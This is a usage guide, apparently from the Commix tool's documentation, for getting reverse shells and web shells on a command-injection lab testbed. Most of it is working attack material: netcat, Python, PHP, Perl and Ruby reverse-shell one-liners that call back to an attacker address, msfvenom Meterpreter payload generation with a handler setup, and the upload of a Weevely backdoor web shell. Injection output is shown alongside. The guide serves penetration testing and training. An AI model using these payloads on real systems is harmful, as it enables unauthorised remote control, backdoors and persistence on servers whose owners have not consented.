This guide covers practical usage of **reverse shells** and **web shells** with Commix, a popular automated command injection exploitation tool. It includes multiple reverse shell techniques (Netcat-based and alternatives) and uploading/executing PHP-based web shells. Live PoC output in this guide was verified against the injection point at `http://localhost:8081/scenarios/regular/GET/classic.php?addr=127.0.0.1`, running the official [commix-testbed](https://github.com/commixproject/commix-testbed) Docker image.

## Contents

- [Reverse Shells](#reverse-shells)
  - [1. Netcat (nc) Reverse Shell](#1-netcat-nc-reverse-shell)
    - [Step 1: Prepare your local listener](#step-1-prepare-your-local-listener)
    - [Step 2: Execute the netcat reverse shell on the target](#step-2-execute-the-netcat-reverse-shell-on-the-target)
    - [Step 3: Using commix's built-in `reverse_tcp` shell module](#step-3-using-commixs-built-in-reverse_tcp-shell-module)
    - [Step 4: Receive the reverse shell connection](#step-4-receive-the-reverse-shell-connection)
  - [2. Reverse shells without netcat](#2-reverse-shells-without-netcat)
    - [Step 1: Prepare your local listener](#step-1-prepare-your-local-listener-1)
    - [Step 2: Execute one of the following reverse shell payloads via commix](#step-2-execute-one-of-the-following-reverse-shell-payloads-via-commix)
    - [Step 3: Run commix with the chosen payload](#step-3-run-commix-with-the-chosen-payload)
    - [Step 4: Catch the reverse shell connection](#step-4-catch-the-reverse-shell-connection)
- [Web shells](#web-shells)
  - [1. Upload and Execute a PHP Meterpreter Shell (Metasploit)](#1-upload-and-execute-a-php-meterpreter-shell-metasploit)
    - [Step 1: Generate the PHP meterpreter payload](#step-1-generate-the-php-meterpreter-payload)
    - [Step 2: Start Metasploit handler](#step-2-start-metasploit-handler)
    - [Step 3: Upload and execute the payload using commix](#step-3-upload-and-execute-the-payload-using-commix)
    - [Step 4: Get your meterpreter session](#step-4-get-your-meterpreter-session)
  - [2. Upload and Use Weevely PHP Web Shell](#2-upload-and-use-weevely-php-web-shell)
    - [Step 1: Generate Weevely backdoor shell](#step-1-generate-weevely-backdoor-shell)
    - [Step 2: Upload weevely.php using commix](#step-2-upload-weevelyphp-using-commix)
    - [Step 3: Connect to the web shell](#step-3-connect-to-the-web-shell)
- [Notes and best practices](#notes-and-best-practices)


---

## Reverse Shells

A **reverse shell** allows you to gain interactive shell access on a remote host by having that host connect back to your local machine.

### 1. Netcat (nc) Reverse Shell

**Overview:**  
Netcat is a versatile networking utility, often referred to as the "Swiss-army knife" for TCP/IP. This method uses netcat on both attacker and victim to establish a reverse shell.

---

#### Step 1: Prepare your local listener

On your attacking machine, start netcat in listening mode on the chosen port (e.g., `1234`):

```bash
nc -lvp 1234
```

Output example:

```
listening on [any] 1234 ...
```

---

#### Step 2: Execute the netcat reverse shell on the target

Run commix with the `--os-cmd` option to launch netcat on the target, connecting back to your machine:

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --os-cmd="nc -e /bin/sh YOUR_IP 1234"
```

Alternatively, depending on the netcat binary present on the target:

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --os-cmd="/bin/nc.traditional -e /bin/sh YOUR_IP 1234"
```

---

#### Step 3: Using commix's built-in `reverse_tcp` shell module

Commix offers an interactive shell option for reverse TCP shells:

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1"
```

Once inside the commix shell, the modes follow a `use` -> `set` -> `run` flow:

```text
commix(os_shell) > use reverse_tcp
commix(reverse_tcp) > set LHOST YOUR_IP
commix(reverse_tcp) > set LPORT 1234
commix(reverse_tcp) > set payload netcat/traditional
commix(reverse_tcp/netcat/traditional) > show options
commix(reverse_tcp/netcat/traditional) > run
```

The shell starts in the `os_shell` mode, where anything that is not one of its own commands is
executed on the target host. The modes and their commands are:

| Mode          | Enter with        | Commands                                                     |
|---------------|-------------------|--------------------------------------------------------------|
| `os_shell`    | `use os_shell`    | `<command>`, `download`, `upload`, `?`, `back`, `quit`        |
| `reverse_tcp` | `use reverse_tcp` | `set payload`, `set`, `show options`, `run`, `?`, `back`      |
| `bind_tcp`    | `use bind_tcp`    | `set payload`, `set`, `show options`, `run`, `?`, `back`      |

> [!NOTE]
> - Modes are selected with `use <mode>`; a bare mode name is not a command.
> - Files are transferred with `download <remote> <local>` and `upload <local> <remote>`. If the local
>   path of a `download` is a directory, the remote file name is kept. Over the time-related
>   techniques the output is recovered character by character, so a transfer costs several requests
>   per character and the file's original formatting is not preserved.
> - Payloads are selected with `set payload <payload>`, e.g. `set payload netcat/traditional` or the
>   fully qualified `set payload reverse_tcp/netcat/traditional`. `set payload` on its own lists every
>   compatible payload, and an incomplete name lists the matching ones.
> - `set LHOST`/`set LPORT` configure a reverse shell; `set RHOST`/`set LPORT` configure a bind shell.
>   `set SRVPORT`/`set URIPATH` apply to the web delivery payloads, and `set HANDLER on` catches the
>   shell locally instead of using an external listener. `show options` prints the current values.
> - Setting an option again overwrites it, so there is no separate command to clear one.
> - `run` generates the selected payload and sends it to the target.
> - `back` deselects the current payload, and a second `back` leaves the mode.
> - Type `?` in any mode for its command list, and press <kbd>Tab</kbd> to complete commands, option
>   names and payload names.

---

#### Step 4: Receive the reverse shell connection

Your listener terminal will show the connection:

```bash
nc -lvp 1234
```

Output:

```
connect to [YOUR_IP] from TARGET_IP 36746
whoami
www-data
```

---

### 2. Reverse shells without netcat

Sometimes, netcat is not available on the target system. Use alternative reverse shell payloads written in scripting languages like `Python`, `PHP`, `Perl`, or `Ruby`.

These payloads initiate a reverse shell back to your machine without needing netcat.

---

#### Step 1: Prepare your local listener

Start netcat listening on your local machine as before:

```bash
nc -lvp 1234
```

---

#### Step 2: Execute one of the following reverse shell payloads via commix

Replace `YOUR_IP` and `1234` accordingly.

**Python reverse shell:**

```bash
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("YOUR_IP",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```

**PHP reverse shell:**

```bash
php -r '$sock=fsockopen("YOUR_IP",1234);exec("/bin/sh -i <&3 >&3 2>&3");'
```

**Perl reverse shell:**

```bash
perl -e 'use Socket;$i="YOUR_IP";$p=1234;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
```

**Ruby reverse shell:**

```bash
ruby -rsocket -e 'exit if fork;c=TCPSocket.new("YOUR_IP",1234);while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'
```

---

#### Step 3: Run commix with the chosen payload:

Example for Python reverse shell:

```bash
python commix.py \
  --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" \
  --os-cmd="python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("YOUR_IP",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'"
```

**PoC (verified against `http://localhost:8081`):** The GET `addr` parameter is the injection point.
Swapping in a harmless `--os-cmd="id"` (in place of the reverse-shell payload, since capturing an
actual callback needs a listener reachable from the target container, which this check does not
have) confirms the injection point itself is real:

```text
Identified the following injection point with a total of 63 HTTP(S) requests:
Parameter: addr (GET)
  * Technique: Results-based
  * Type: Classic command injection
  * Payload: DEV;echo ZOPOAQ$((74+97))$(echo ZOPOAQ)ZOPOAQ;

  * Technique: Boolean-based
  * Type: Blind command injection
  * Payload: DEV;VUR="$(echo HCYNZS)";if [ ${#VUR} -eq 6 ];then echo QWHKWV;fi;

  * Technique: Time-based
  * Type: Blind command injection
  * Payload: DEV;VUR=$(echo QDGNVH);VUR1=${#VUR};sleep $((5*(6==$VUR1)));

  * Technique: File-based
  * Type: Blind command injection
  * Payload: DEV;echo ANNHDX >/var/www/commix-testbed.com/public_html/ANNHDX.txt;
[23:16:43] [info] Fetching the target environment.
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
Command shell: 'POSIX'
[23:16:43] [info] Executing operating system command: 'id'.
Execution output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
```

The `www-data` in the "Expected output" block below matches this - the page runs as `www-data`, so a
reverse shell caught with a real listener would show the same user, but that final callback was not
re-verified here.

---

#### Step 4: Catch the reverse shell connection

On your local listener terminal:

```bash
nc -lvp 1234
```

Expected output:

```
connect to [YOUR_IP] from TARGET_IP 43712
/bin/sh: 0: can't access tty; job control turned off
$ whoami
www-data
```

---
## Web shells

Web shells allow interactive command execution or file management via a web server, usually by uploading or creating a malicious script on the target.

---

### 1. Upload and Execute a PHP Meterpreter Shell (Metasploit)

---

#### Step 1: Generate the PHP meterpreter payload

```bash
msfvenom -p php/meterpreter/reverse_tcp LHOST=YOUR_IP LPORT=4444 -e php/base64 -f raw > /root/Desktop/msfvenom.php
```

> [!NOTE]
> Add PHP tags manually to the file if not included:

```php
<?php
// Payload code here
?>
```

---

#### Step 2: Start Metasploit handler

Open `msfconsole` and run:

```text
use exploit/multi/handler
set payload php/meterpreter/reverse_tcp
set LHOST YOUR_IP
set LPORT 4444
exploit
```

---

#### Step 3: Upload and execute the payload using commix

```bash
python commix.py \
  --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" \
  --file-write="/root/Desktop/msfvenom.php" \
  --file-dest="/var/www/msfvenom.php" \
  --os-cmd="php -f /var/www/msfvenom.php"
```

---

#### Step 4: Get your meterpreter session

Once the payload executes, Metasploit will open a session:

```
meterpreter > sysinfo
Computer    : target-hostname
OS          : Linux ...
Meterpreter : php/php
```

---

### 2. Upload and Use Weevely PHP Web Shell

---

#### Step 1: Generate Weevely backdoor shell

```bash
weevely generate commix
```

Output:

```
[generate.php] Backdoor file 'weevely.php' created with password 'commix'
```

---

#### Step 2: Upload weevely.php using commix

```bash
python commix.py \
  --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" \
  --file-write="/root/Desktop/weevely.php" --file-dest="/var/www/html/cmd/"
```

---

#### Step 3: Connect to the web shell

Access Weevely interface:

```bash
weevely http://commix-testbed/cmd/weevely.php commix
```

Example session output:

```
www-data@target:/var/www/html/cmd$ ls -la
total 16
-rw-r--r-- 1 www-data www-data  606 May 18 02:02 weevely.php
```

---
## Notes and best practices

- Replace `YOUR_IP` and `TARGET_IP` with appropriate attacker and target IP addresses.
- Choose the reverse shell method based on the environment and available binaries on the target.
- Use netcat where possible for simplicity; fallback to scripting languages if netcat is missing.
- Always validate your payload syntax for correct escaping and quoting.
- Use Metasploit or Weevely for advanced post-exploitation and persistence.
- Ensure your listener port is open and not blocked by firewalls.
- A bind shell stops listening once the session ends, so the port does not stay open on the target
  after you disconnect. Anything a payload needs on disk - a named pipe, a small script - is removed
  by the payload itself when the shell it served exits.
- Respect legal and ethical guidelines when performing penetration testing.

